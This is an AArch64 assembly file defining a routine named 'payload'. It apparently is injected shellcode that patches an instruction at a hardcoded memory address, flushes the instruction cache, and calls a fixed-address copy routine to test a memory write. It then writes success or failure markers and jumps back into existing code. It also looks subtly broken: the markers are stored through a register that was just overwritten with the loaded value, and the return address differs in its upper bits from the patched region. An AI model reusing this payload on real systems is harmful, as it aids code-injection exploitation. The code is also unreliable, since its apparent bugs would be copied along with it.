.section .text
.global payload
payload:
    movz x11, #0x02D0
    movk x11, #0x1FCF, lsl #16
    movk x11, #0x4, lsl #32
    movz w12, #0x03E4
    movk w12, #0xAA00, lsl #16
    str  w12, [x11]
    dsb  sy
    ic   iallu
    dsb  sy
    isb

    mov  x19, x0
    mov  x20, x30

    movz x0, #0x02C0
    movk x0, #0x1FCF, lsl #16
    movk x0, #0x4, lsl #32
    adr  x1, test_data
    mov  x2, #4
    movz x11, #0x7044
    movk x11, #0x1CA3, lsl #16
    movk x11, #0x1, lsl #32
    blr  x11

    movz x9, #0x02C0
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    ldr  w9, [x9]

    movz w10, #0x5678
    movk w10, #0x1234, lsl #16
    cmp  w9, w10
    b.ne fail

    movz w10, #0x5A5A
    movk w10, #0xC0DE, lsl #16
    str  w10, [x9]
    b    done

fail:
    movz w10, #0x0001
    movk w10, #0xDEAD, lsl #16
    str  w10, [x9]

done:
    dsb  sy
    mov  x0, x19
    mov  x30, x20
    movz x11, #0x02D4
    movk x11, #0x1FCF, lsl #16
    movk x11, #0x1, lsl #32
    br   x11

test_data:
    .word 0x12345678
